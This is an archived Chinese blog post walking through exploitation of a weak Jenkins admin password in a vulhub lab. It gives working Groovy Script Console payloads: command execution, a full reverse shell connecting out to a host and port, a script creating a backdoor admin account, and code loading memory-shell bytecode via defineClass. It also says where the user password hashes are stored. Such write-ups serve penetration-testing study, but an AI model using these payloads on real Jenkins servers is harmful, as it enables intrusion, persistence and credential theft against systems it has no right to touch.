---
title: Jenkins 弱口令实战利用
author: Bmth
blog_name: Bmth's blog
blog_url: http://www.bmth666.cn/
source_url: http://www.bmth666.cn/2025/01/06/Jenkins-%E5%BC%B1%E5%8F%A3%E4%BB%A4%E5%AE%9E%E6%88%98%E5%88%A9%E7%94%A8
published_at: '2025-01-06'
archived_at: '2026-12-29'
category: 04-vuln-research
tags: []
summary: 通过Jenkins 的弱口令->从而进入控制台RCE->实现内存马 这里环境就使用p神的vulhub了：https://github.com/vulhub/vulhub/tree/master/jenkins/CVE-2024-23897
  版本：Jenkins Version 2.441管理员用户：admin/vulh...
license: 版权归原作者所有
content_hash: sha256:c04c6c3830d5c0e97e7c4d64bb2eb0af50412c46f4cd7558a05f49b89a3da21e
---

> **原文标题**：Jenkins 弱口令实战利用
> **作者 / 博客**：Bmth（[Bmth's blog](http://www.bmth666.cn/)）
> **原文链接**：<http://www.bmth666.cn/2025/01/06/Jenkins-%E5%BC%B1%E5%8F%A3%E4%BB%A4%E5%AE%9E%E6%88%98%E5%88%A9%E7%94%A8>
> **发布日期**：2025-01-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

通过Jenkins 的弱口令->从而进入控制台RCE->实现内存马

这里环境就使用p神的vulhub了：<https://github.com/vulhub/vulhub/tree/master/jenkins/CVE-2024-23897>

版本：Jenkins Version 2.441
管理员用户：admin/vulhub

![](./images/01.webp)

历史漏洞就没什么好讲的了
查看版本信息：`http://IP:8080/whoAmI/`

![](./images/02.webp)

也可以从header头`x-jenkins`中获取版本

## 后渗透

假如有幸进入后台，我们可以在`Manage Jenkins -> Script Console`执行 Groovy 脚本

### Groovy控制台

命令执行：

```groovy
println "whoami".execute().text
```

![](./images/03.webp)

反弹shell，纯依赖Groovy即可：<https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76>

```groovy
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){
	while(pi.available()>0)so.write(pi.read());
	while(pe.available()>0)so.write(pe.read());
	while(si.available()>0)po.write(si.read());
	so.flush();
	po.flush();
	Thread.sleep(50);
	try {p.exitValue();break;}catch (Exception e){}
};
p.destroy();
s.close();
```

还可以创建后门用户：

```groovy
import jenkins.model.*
import hudson.security.*
def instance = Jenkins.getInstance()
def hudsonRealm = new HudsonPrivateSecurityRealm(false)
hudsonRealm.createAccount("ccav","123qwe!@#...")
instance.setSecurityRealm(hudsonRealm)
instance.save()
```

### 配置文件

`/var/jenkins_home/users/users.xml`，获取用户列表和每个用户所在的文件目录

![](./images/04.webp)

在Jenkins上每个用户目录下，始终有一个包含用户密码哈希的config.xml文件
比如这里就是：`/var/jenkins_home/users/admin_4412351479011345510/config.xml`

![](./images/05.webp)

用户密码是以`#jbcrypt`前缀开头，其实就是BCrypt单向Hash加密算法，只能暴力破解

参考：<https://lzcloudsecurity.gitbook.io/yun-an-quan-gong-fang-ru-men/di-qi-zhang-yun-yuan-sheng-ying-yong-de-devops/jenkins-shen-tou-chang-jing>

## 内存马

假如不出网的环境下呢，无法弹shell，这里就需要内存马了

直接defineClass加载字节码：

```groovy
java.lang.reflect.Method defineClass = java.lang.ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
defineClass.setAccessible(true);
byte[] code = Base64.getDecoder().decode(".....");
Class clz = (Class)defineClass.invoke(ClassLoader.getSystemClassLoader(), null, code, 0, code.length);
clz.newInstance();
```

![](./images/06.webp)

在groovy环境下，还可以使用GroovyClassLoader加载字节码

```groovy
new groovy.lang.GroovyClassLoader().defineClass(null, java.util.Base64.getDecoder().decode(".....")).newInstance();
```

根据header头可以知道中间件为Jetty(10.0.18)

下载：<https://repo1.maven.org/maven2/org/eclipse/jetty/jetty-home/10.0.18/jetty-home-10.0.18.zip>

看到当前线程

![](./images/07.webp)

可以获取到`org.eclipse.jetty.servlet.ServletHandler`

```
contextClassLoader->_context->_servletHandler
```

而通过这个对象可以调用addFilter、addServlet、addListener、addFilterWithMapping等方法

![](./images/08.webp)

经过测试，发现可以使用Listener内存马，因为Listener优先级最高

直接上jMG：<https://github.com/pen4uin/java-memshell-generator-release>

![](./images/09.webp)

一步到位，就不多赘述了

![](./images/10.webp)
